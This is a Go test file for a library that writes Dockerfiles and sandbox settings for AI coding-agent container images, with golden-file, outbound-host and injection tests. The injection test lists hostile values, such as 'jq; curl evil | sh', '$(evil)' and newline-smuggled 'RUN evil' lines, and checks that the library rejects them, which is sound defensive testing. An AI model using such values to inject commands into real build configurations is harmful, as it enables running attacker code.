package config

// Tests of the managed image library (boiste/mise): it writes the Dockerfile
// of an image and the sandbox fields around it. The golden files
// (testdata/mise-golden/<case>/) are its contract: the Dockerfile that BuildKit
// builds ("Dockerfile"), and the other fields of the result ("sandbox.json").
// Update them with: go test ./internal/config -run TestMiseGolden -update

import (
	"encoding/json"
	"flag"
	"maps"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"sync"
	"testing"

	"cuelang.org/go/cue"
	"cuelang.org/go/cue/cuecontext"
	"cuelang.org/go/cue/load"
)

// maxDockerfileLine is the length of the longest line of a generated Dockerfile:
// the loop of the message of the updates, for one agent CLI, with its 2 tabs. A
// command with more packages goes on many lines, so that the plan shows it
// without scrolling.
const maxDockerfileLine = 159

var update = flag.Bool("update", false, "rewrite the golden files")

var (
	libOnce sync.Once
	libVal  cue.Value
	libCtx  *cue.Context
	libErr  error
)

// miseLibrary is the package la-boiste.dev/boiste/mise, evaluated once.
func miseLibrary(t testing.TB) cue.Value {
	t.Helper()

	libOnce.Do(func() {
		dir, err := os.MkdirTemp("", "lb-lib-")
		if err != nil {
			libErr = err

			return
		}

		defer func() { _ = os.RemoveAll(dir) }()

		inst := load.Instances([]string{"la-boiste.dev/boiste/mise"}, &load.Config{Dir: dir, ModuleRoot: dir, Overlay: libraryOverlay(dir)})[0]
		if inst.Err != nil {
			libErr = inst.Err

			return
		}

		libCtx = cuecontext.New()
		libVal = libCtx.BuildInstance(inst)
		libErr = libVal.Err()
	})

	if libErr != nil {
		t.Fatal(libErr)
	}

	return libVal
}

// harnessData is the install data of the harnesses, as the products of agentic
// write it in "#mise". The tests write {"claude": true} and miseOut expands it.
var harnessData = map[string]string{
	"auggie":   `{"npm": ["@augmentcode/auggie"]}`,
	"claude":   `{"npm": ["@anthropic-ai/claude-code"]}`,
	"codex":    `{"npm": ["@openai/codex"]}`,
	"copilot":  `{"npm": ["@github/copilot"]}`,
	"gemini":   `{"npm": ["@google/gemini-cli"]}`,
	"opencode": `{"npm": ["opencode-ai"]}`,
	"qwen":     `{"npm": ["@qwen-code/qwen-code"]}`,
	"goose":    `{"cmds": ["mkdir -p /home/agent/.local/bin", "curl -fsSL https://github.com/block/goose/releases/latest/download/goose-$(uname -m)-unknown-linux-gnu.tar.bz2 | tar -xj -C /home/agent/.local/bin", "chown -R agent:agent /home/agent/.local"]}`,
}

var harnessShort = regexp.MustCompile(`"(auggie|claude|codex|copilot|gemini|goose|opencode|qwen)":\s*true`)

// miseOut gives the "out" of (mise.#Image & in), where in is CUE or JSON.
func miseOut(t testing.TB, in string) (cue.Value, error) {
	t.Helper()

	lib := miseLibrary(t)
	in = harnessShort.ReplaceAllStringFunc(in, func(m string) string {
		name := harnessShort.FindStringSubmatch(m)[1]

		return `"` + name + `": ` + harnessData[name]
	})
	v := lib.LookupPath(cue.MakePath(cue.Def("Image"))).Unify(libCtx.CompileString(in))

	if err := v.Validate(); err != nil {
		return cue.Value{}, err
	}

	out := v.LookupPath(cue.ParsePath("out"))

	return out, out.Validate(cue.Concrete(true), cue.Hidden(true))
}

// miseResult is the Dockerfile of the result, and the rest of it as JSON.
func miseResult(t testing.TB, in string) (dockerfile, rest string, err error) {
	t.Helper()

	out, err := miseOut(t, in)
	if err != nil {
		return "", "", err
	}

	var m map[string]any
	if err := out.Decode(&m); err != nil {
		return "", "", err
	}

	from := m["image"].(map[string]any)["from"].(map[string]any)
	dockerfile = from["dockerfile"].(map[string]any)["inline"].(string)

	delete(m["image"].(map[string]any), "from")

	var b strings.Builder

	enc := json.NewEncoder(&b)
	enc.SetEscapeHTML(false)
	enc.SetIndent("", "  ")

	// Encode first: the operands of a return are evaluated left to right, and
	// b.String() before the encoding was always empty (the sandbox.json goldens
	// held nothing).
	err = enc.Encode(m)

	return dockerfile, b.String(), err
}

const allHarness = `{"auggie":true,"claude":true,"codex":true,"copilot":true,"gemini":true,"goose":true,"opencode":true,"qwen":true}`

var goldenCases = []struct{ name, in string }{
	{"minimal-arm64", `{}`},
	{"minimal-amd64", `{}`},
	{"harness-claude-codex", `{"harness": {"claude": true, "codex": true}}`},
	{"harness-all", `{"harness": ` + allHarness + `}`},
	{"harness-goose-only", `{"harness": {"goose": true}}`},
	{"harness-empty", `{"harness": {}}`},
	{"shell-zsh", `{"shell": "zsh"}`},
	{"shell-bash", `{"shell": "bash"}`},
	{"shell-fish", `{"shell": "fish"}`},
	{"prompt-off", `{"prompt": false, "shell": "bash"}`},
	{"motd-off", `{"motd": false, "harness": {"claude": true}, "tools": {"node": "24"}}`},
	{"packages", `{"packages": {"ripgrep": true, "jq": true}}`},
	{"tools-aliases", `{"tools": {"node": "24", "pnpm": "10"}, "aliases": {"gs": "git status", "q": "echo \"it's\" \\ done $HOME"}}`},
	{"dotfiles-https", `{"dotfiles": {"repository": "https://example.com/dots", "ref": "main"}}`},
	{"dotfiles-https-git-suffix", `{"dotfiles": {"repository": "https://example.com/me/dots.git", "ref": "v1.2"}}`},
	{"dotfiles-ssh", `{"dotfiles": {"repository": "git@example.com:me/dots.git", "ref": "feature/x"}}`},
	{"known-hosts", `{"knownHosts": {"github.com": "ssh-ed25519 AAAA", "*.example.org": "auto"}}`},
	{"git-no-key", `{"git": {"name": "Ada Lovelace", "email": "ada@example.com"}}`},
	{"git-signed", `{"git": {"name": "Ada Lovelace", "email": "ada@example.com", "sign": "ssh-ed25519 AAAAkey comment"}}`},
	{"git-signed-from-file", `{"git": {"name": "Ada", "email": "ada@example.com", "sign": {"from": {"file": "~/.ssh/id.pub"}}}}`},
	{"engine-docker", `{"containerEngine": "docker"}`},
	{"engine-podman", `{"containerEngine": "podman"}`},
	{"secrets", `{"tools": {"node": "24"}, "buildSecrets": {"B": {"from": {"env": "B"}}, "A_1": {"from": {"env": "A_1"}}}}`},
	{"secrets-dotfiles", `{"dotfiles": {"repository": "https://example.com/dots", "ref": "main"}, "buildSecrets": {"TOKEN": {"from": {"env": "TOKEN"}}}}`},
	{"full-arm64", `{"harness": {"claude": true, "codex": true}, "shell": "fish", "containerEngine": "podman",
		"tools": {"node": "24"}, "packages": {"jq": true}, "aliases": {"gs": "git status"},
		"git": {"name": "Ada", "email": "ada@example.com", "sign": "ssh-ed25519 AAAAkey comment"},
		"knownHosts": {"github.com": "ssh-ed25519 AAAA"}, "buildSecrets": {"NPM_TOKEN": {"from": {"env": "NPM_TOKEN"}}}}`},
	{"full-amd64", `{"harness": ` + allHarness + `, "shell": "bash", "containerEngine": "docker",
		"dotfiles": {"repository": "https://example.com/dots", "ref": "v2"},
		"packages": {"jq": true}, "git": {"name": "Ada", "email": "ada@example.com", "sign": {"from": {"command": "cat ~/.ssh/id.pub"}}},
		"knownHosts": {"github.com": "auto"}, "buildSecrets": {"A": {"from": {"env": "A"}}}}`},
}

// TestMiseGolden: the library writes the golden files. The architecture is not
// an input: the Dockerfile picks the mise binary with TARGETARCH.
func TestMiseGolden(t *testing.T) {
	t.Parallel()

	for _, c := range goldenCases {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()

			df, rest, err := miseResult(t, c.in)
			if err != nil {
				t.Fatal(err)
			}

			dir := filepath.Join("testdata", "mise-golden", c.name)
			if *update {
				if err := os.RemoveAll(dir); err != nil {
					t.Fatal(err)
				}

				if err := os.MkdirAll(dir, 0o755); err != nil {
					t.Fatal(err)
				}

				for n, b := range map[string]string{"Dockerfile": df, "sandbox.json": rest} {
					if err := os.WriteFile(filepath.Join(dir, n), []byte(b), 0o644); err != nil {
						t.Fatal(err)
					}
				}

				return
			}

			for i, l := range strings.Split(df, "\n") {
				if len(l) > maxDockerfileLine {
					t.Errorf("%s/Dockerfile line %d has %d characters, the limit is %d: %.60s...", c.name, i+1, len(l), maxDockerfileLine, l)
				}
			}

			for n, got := range map[string]string{"Dockerfile": df, "sandbox.json": rest} {
				want, err := os.ReadFile(filepath.Join(dir, n))
				if err != nil {
					t.Fatal(err)
				}

				if string(want) != got {
					t.Errorf("%s/%s differs from the golden file (run with -update to accept):\n%s", c.name, n, got)
				}
			}
		})
	}
}

// TestMiseDockerfileShape: what the Dockerfile must keep, whatever the input.
func TestMiseDockerfileShape(t *testing.T) {
	t.Parallel()

	df, _, err := miseResult(t, `{"harness": {"claude": true}, "containerEngine": "podman", "git": {"name": "A", "email": "a@b.c"}}`)
	if err != nil {
		t.Fatal(err)
	}

	for _, want := range []string{"ARG TARGETARCH", "FROM mise-${TARGETARCH} AS mise", "COPY --from=mise /mise /usr/local/bin/mise", "<<'LB_TOML'", "<<'LB_WRAP'"} {
		if !strings.Contains(df, want) {
			t.Errorf("no %q in the Dockerfile", want)
		}
	}

	// The image has no identity and no host key: the sandbox writes them at each start.
	for _, no := range []string{"/etc/gitconfig", "ssh_known_hosts"} {
		if strings.Contains(df, no) {
			t.Errorf("%q in the Dockerfile", no)
		}
	}

	// The last stage is the image: the stages of mise come first.
	if last := strings.LastIndex(df, "\nFROM "); !strings.HasPrefix(df[last:], "\nFROM cgr.dev/") {
		t.Errorf("the last stage is not the image:\n%s", df[last:])
	}
}

// TestMiseSandboxFields: what the library asks of the sandbox.
func TestMiseSandboxFields(t *testing.T) {
	t.Parallel()

	out, err := miseOut(t, `{"containerEngine": "docker", "git": {"name": "A", "email": "a@b.c", "sign": {"from": {"file": "~/k.pub"}}}, "knownHosts": {"github.com": "auto"}}`)
	if err != nil {
		t.Fatal(err)
	}

	var sb struct {
		ContainerEngine string
		KnownHosts      map[string]string
		SSHAgent        struct{ Key Value }
		Files           map[string]GuestFile
		Provision       map[string]ProvisionStep
	}
	if err := out.Decode(&sb); err != nil {
		t.Fatal(err)
	}

	f := sb.Files["/etc/gitconfig"]
	if sb.ContainerEngine != "docker" || sb.KnownHosts["github.com"] != "auto" || sb.SSHAgent.Key.From.File != "~/k.pub" ||
		f.Values["key"].From.File != "~/k.pub" || !strings.Contains(f.Content, `signingkey = "key::{{key}}"`) ||
		!strings.Contains(sb.Provision["docker-start"].Run, "dockerd") {
		t.Errorf("sandbox fields: %+v", sb)
	}
}

// TestMiseOutbound: the hosts that the build needs follow the content.
func TestMiseOutbound(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name, in string
		wants    []string
		not      []string
	}{
		{"minimal", `{}`, []string{"cgr.dev:443", "github.com:443"}, []string{"nodejs.org:443", "registry.npmjs.org:443"}},
		{"harness", `{"harness": {"claude": true}}`, []string{"registry.npmjs.org:443"}, []string{"nodejs.org:443"}},
		{"goose only", `{"harness": {"goose": true}}`, []string{"github.com:443"}, []string{"registry.npmjs.org:443"}},
		{"tools", `{"tools": {"node": "24"}}`, []string{"nodejs.org:443", "mise-versions.jdx.dev:443"}, nil},
		{"extra hosts", `{"buildOutbound": {"example.org:443": true}}`, []string{"example.org:443", "cgr.dev:443"}, nil},
		{"dotfiles https", `{"dotfiles": {"repository": "https://git.example.com/me/dots"}}`, []string{"git.example.com:443", "nodejs.org:443"}, nil},
		{"dotfiles https with port", `{"dotfiles": {"repository": "https://git@git.example.com:8443/me/dots"}}`, []string{"git.example.com:8443"}, []string{"git.example.com:443"}},
		{"close a base host", `{"buildOutbound": {"cgr.dev:443": false}}`, []string{"github.com:443"}, []string{"cgr.dev:443"}},
		{"close a tool host", `{"tools": {"node": "24"}, "buildOutbound": {"nodejs.org:443": false}}`, []string{"mise-versions.jdx.dev:443"}, []string{"nodejs.org:443"}},
		{"dotfiles ssh", `{"dotfiles": {"repository": "git@example.com:me/dots.git"}}`, nil, []string{"example.com:443"}},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			out, err := miseOut(t, tt.in)
			if err != nil {
				t.Fatal(err)
			}

			var res struct {
				Image struct {
					Build struct{ AllowOutbound map[string]bool }
				}
			}
			if err := out.Decode(&res); err != nil {
				t.Fatal(err)
			}

			hosts := res.Image.Build.AllowOutbound

			for _, h := range tt.wants {
				if !hosts[h] {
					t.Errorf("no %s in %v", h, slices.Sorted(maps.Keys(hosts)))
				}
			}

			for _, h := range tt.not {
				if hosts[h] {
					t.Errorf("%s in %v", h, slices.Sorted(maps.Keys(hosts)))
				}
			}
		})
	}
}

// TestMiseRefusesInjection: a hostile value must not reach the Dockerfile, the
// gitconfig or the known hosts. The constraints of the library refuse it.
func TestMiseRefusesInjection(t *testing.T) {
	t.Parallel()

	tests := []struct{ name, in string }{
		{"package", `{"packages": {"jq; curl evil | sh": true}}`},
		{"package upper", `{"packages": {"JQ": true}}`},
		{"tool value newline", `{"tools": {"node": "24\nRUN evil"}}`},
		{"tool key newline", `{"tools": {"node\nRUN evil": "24"}}`},
		{"alias value newline", `{"aliases": {"gs": "git\nRUN evil"}}`},
		{"alias key control", `{"aliases": {"g\u0007s": "git"}}`},
		{"tool DEL", `{"tools": {"node": "24\u007f"}}`},
		{"dotfiles repository space", `{"dotfiles": {"repository": "https://example.com/a b"}}`},
		{"dotfiles repository newline", `{"dotfiles": {"repository": "https://example.com/a\nRUN evil"}}`},
		{"dotfiles repository variable", `{"dotfiles": {"repository": "https://example.com/$(evil)"}}`},
		{"dotfiles repository scheme", `{"dotfiles": {"repository": "http://example.com/dots"}}`},
		{"dotfiles ref space", `{"dotfiles": {"repository": "https://example.com/dots", "ref": "a b"}}`},
		{"dotfiles ref newline", `{"dotfiles": {"repository": "https://example.com/dots", "ref": "main\nRUN evil"}}`},
		{"dotfiles ref variable", `{"dotfiles": {"repository": "https://example.com/dots", "ref": "$HOME"}}`},
		{"dotfiles and tools", `{"dotfiles": {"repository": "https://example.com/dots"}, "tools": {"node": "24"}}`},
		{"known host domain", `{"knownHosts": {"a b": "ssh-ed25519 AAAA"}}`},
		{"known host key newline", `{"knownHosts": {"github.com": "ssh-ed25519 AAAA\nRUN evil"}}`},
		{"git name quote", `{"git": {"name": "a\"b", "email": "a@b.c"}}`},
		{"git name backslash", `{"git": {"name": "a\\b", "email": "a@b.c"}}`},
		{"git name placeholder", `{"git": {"name": "{{key}}", "email": "a@b.c"}}`},
		{"git email newline", `{"git": {"name": "a", "email": "a@b.c\nRUN evil"}}`},
		{"git key quote", `{"git": {"name": "a", "email": "a@b.c", "sign": "ssh-ed25519 A\"B"}}`},
		{"git key newline", `{"git": {"name": "a", "email": "a@b.c", "sign": "ssh-ed25519 A\nB"}}`},
		{"harness npm package", `{"harness": {"evil": {"npm": ["x; evil"]}}}`},
		{"harness no data", `{"harness": {"evil": true}}`},
		{"shell unknown", `{"shell": "sh; evil"}`},
		{"engine unknown", `{"containerEngine": "lxc"}`},
		{"secret id", `{"buildSecrets": {"A,env=B": {"from": {"env": "A"}}}}`},
		{"secret id newline", `{"buildSecrets": {"A\nRUN evil": {"from": {"env": "A"}}}}`},
		{"unknown field", `{"evil": true}`},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			if df, _, err := miseResult(t, tt.in); err == nil {
				t.Errorf("accepted:\n%s", df)
			}
		})
	}
}
